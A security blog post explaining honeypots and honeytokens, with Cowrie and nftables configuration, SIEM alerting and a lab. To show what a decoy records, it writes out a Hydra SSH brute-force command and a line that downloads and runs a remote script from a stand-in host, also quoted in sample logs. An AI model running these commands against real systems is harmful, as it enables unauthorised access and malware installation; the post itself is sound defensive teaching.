---
title: "Honeypots and deception: letting the attacker find you"
description: "A honeypot has no legitimate users, so every connection is a signal. How honeypots and honeytokens work, how to configure Cowrie and OpenCanary, how to isolate them with nftables and send alerts to the SIEM, with a guided lab."
slug: "honeypots-and-deception"
date: 2026-10-12T09:00:00+02:00
lastmod: 2026-10-12T09:00:00+02:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - IDS/IPS
    - Attacks
    - Linux
keywords:
    - honeypot
    - deception
    - honeytoken
    - Cowrie
    - OpenCanary
    - Canarytokens
    - MITRE Engage
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "MITRE Engage Matrix"
    description: The MITRE framework for planning adversary engagement and deception activities.
    website: https://engage.mitre.org/wp-content/uploads/2022/05/MITRE-Engage-Matrix.pdf
  - title: "Cowrie — SSH/Telnet honeypot"
    description: The project and documentation of the medium-interaction honeypot used in the lab.
    website: https://github.com/cowrie/cowrie
  - title: "OpenCanary"
    description: Thinkst's lightweight honeypot that emulates multiple services and emits JSON alerts.
    website: https://github.com/thinkst/opencanary
---

## Why it matters

Almost all detection relies on telling "odd" traffic apart from normal traffic, and normal traffic is huge
and noisy: hence the false positives of the [SIEM]({{< relref "post/siem-log-correlation" >}}) and the
[Suricata]({{< relref "post/ids-ips-suricata" >}}) rules nobody reads any more. A **honeypot** turns the
problem around: it's a system (or a service, or a file) that **no legitimate user has any reason to
touch**. If something contacts it, it's scanning, lateral movement or malware. The signal-to-noise ratio
is very high.

It's the natural complement to [microsegmentation]({{< relref "post/network-microsegmentation" >}}):
segmentation limits where the attacker can go, **deception** warns you when they try to get there. It
doesn't replace firewalls and patching: it's a burglar alarm, not an armoured door.

## How it works

There are three families, by level of interaction and risk:

- **Low interaction**: they only emulate the banner and a few responses (OpenCanary). Easy to manage, low risk, they only fool scanners.
- **Medium interaction**: they emulate a shell or a service convincingly, but everything is sandboxed (Cowrie for SSH/Telnet). They record credentials and commands.
- **High interaction**: real, complete, sacrificial systems. Maximum intelligence value, maximum risk: if the attacker takes control, it's a foothold in your network.

Alongside honeypots there are **honeytokens** (Canarytokens): fake credentials, files, DNS records or AWS
keys that serve no purpose but raise an alert when used. The catalogue of techniques is in **MITRE
Engage**, which maps deception activities onto ATT&CK techniques.

```mermaid
flowchart LR
    A[Attacker] -->|scan / brute force| H[Honeypot<br/>decoy VLAN]
    H -->|JSON logs| C[Collector]
    C --> S[SIEM]
    S -->|alert + IP block| F[Firewall]
    A -.->|blocked| P[Production network]
    F --- P
```

The statistical value is simple. If an attacker exploring the network touches each host with probability
$p$ and you have placed $n$ decoys indistinguishable from real hosts, the probability of detecting them at
least once is

$$
P_{\text{detect}} = 1 - (1 - p)^n
$$

With $p = 0{,}05$ and $n = 20$ decoys you get $P \approx 0{,}64$; with $n = 60$ you pass $95\%$. A few
decoys well spread across the internal VLANs make lateral movement expensive.

## The attack (what the honeypot sees)

Any random bot on the Internet tries dozens of SSH credentials a minute. From the attacker's side:

```bash
# typical brute force against an exposed SSH port
hydra -L users.txt -P rockyou-top1000.txt -t 4 ssh://203.0.113.50

# after a successful login: reconnaissance and payload download
uname -a; cat /proc/cpuinfo | grep name | head -1
wget http://198.51.100.9/x.sh -O /tmp/x.sh && sh /tmp/x.sh
```

Cowrie accepts the login (configurable), presents a fake shell and records everything: credentials tried,
commands typed, URLs downloaded (and it saves the files in quarantine). The event is one JSON object per
line:

```json
{"eventid":"cowrie.login.success","username":"root","password":"admin123",
 "src_ip":"198.51.100.77","session":"a1b2c3d4","timestamp":"2026-10-12T07:31:02Z"}
{"eventid":"cowrie.command.input","input":"wget http://198.51.100.9/x.sh -O /tmp/x.sh",
 "src_ip":"198.51.100.77","session":"a1b2c3d4"}
```

All the addresses above are documentation addresses (RFC 5737): don't contact them.

## The defence

The critical point is **isolation**: the honeypot must be visible to the attacker but unable to reach
production. Put it in a dedicated VLAN and allow only inbound traffic to the bait ports and outbound
traffic to the collector:

```nginx {hl_lines=[7,9,11]}
table inet decoy {
  chain forward {
    type filter hook forward priority 0; policy drop;
    ct state established,related accept

    # from outside to the bait ports only
    iifname "wan0" ip daddr 10.66.0.10 tcp dport { 22, 23, 80 } accept
    # the decoy may only send logs to the collector
    iifname "decoy0" ip daddr 10.20.0.5 tcp dport 5514 accept
    # everything else from the decoy, production included, is blocked and logged
    iifname "decoy0" log prefix "DECOY-EGRESS " counter drop
  }
}
```

Mind Internet egress: an SSH honeypot that can download real payloads becomes a botnet node. Better to deny
it (Cowrie can still fetch the file through a controlled proxy if needed). The Cowrie configuration moves
the real SSH to another port and makes the bait listen on 2222, redirected from 22:

```ini {hl_lines=[3,5,8]}
# etc/cowrie.cfg
[ssh]
listen_endpoints = tcp:2222:interface=0.0.0.0
version = SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3

[honeypot]
hostname = db-prod-03
auth_class = AuthRandom
```

Practical rules for a believable and safe decoy:

1. **Plausible name and banner** (`db-prod-03`, a realistic OpenSSH version): a honeypot called `honeypot01` is spotted at once.
2. **Alerts to the SIEM**: ship the JSON with syslog/Filebeat and write a rule that raises high severity on *any* connection from the internal network to the decoy.
3. **No real data** and no credentials reused elsewhere.
4. **Patch and monitor** your honeypot: it's exposed to the Internet by definition.
5. Add **honeytokens** where the attacker looks (a `passwords.xlsx` file on a share, a fake AWS key in the repo).

## Lab

With [containerlab]({{< relref "post/network-security-roadmap" >}}) create three nodes: `attacker`, `decoy`
(Cowrie) and `siem` (even just `tail -f`).

1. Start Cowrie on `decoy` and get port 22 to reach the bait.
2. From the `attacker` run a Hydra brute force and then a successful login.
3. Find the executed command and the source address in the logs.
4. Add the nftables egress rule and check that the decoy cannot reach `lan0`.
5. Question: why is a decoy that can freely reach the Internet worse than no decoy?

{{< rawhtml >}}
<details><summary>Solution</summary>
<ol>
<li>With nftables: <code>nft add rule ip nat prerouting iifname "wan0" tcp dport 22 redirect to :2222</code> (table <code>nat</code> with a prerouting hook).</li>
<li><code>hydra -l root -P pass.txt -t 4 ssh://decoy</code>; with <code>AuthRandom</code> sooner or later an attempt gets through.</li>
<li><code>jq 'select(.eventid=="cowrie.command.input") | {src_ip,input}' var/log/cowrie/cowrie.json</code>.</li>
<li>From inside the decoy, <code>ping 10.20.0.1</code> must fail and <code>DECOY-EGRESS</code> must show up in <code>journalctl -k</code>.</li>
<li>Because the attacker can use it as a base for attacks on third parties (with your IP), download tools and scan other networks: the legal and reputational risk outweighs the benefit. Egress must be denied or filtered.</li>
</ol>
</details>
{{< /rawhtml >}}

## Conclusion

Honeypots and honeytokens don't stop attacks, but they turn silence into a signal: where before there was
one log among millions, now there is an event that shouldn't exist. The cost is low, as long as you respect
isolation and connect the alerts to someone who reads them. The natural next step is to automate the
response, blocking the source address on all firewalls after the first contact.

**Next in the series:** out-of-series extra · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
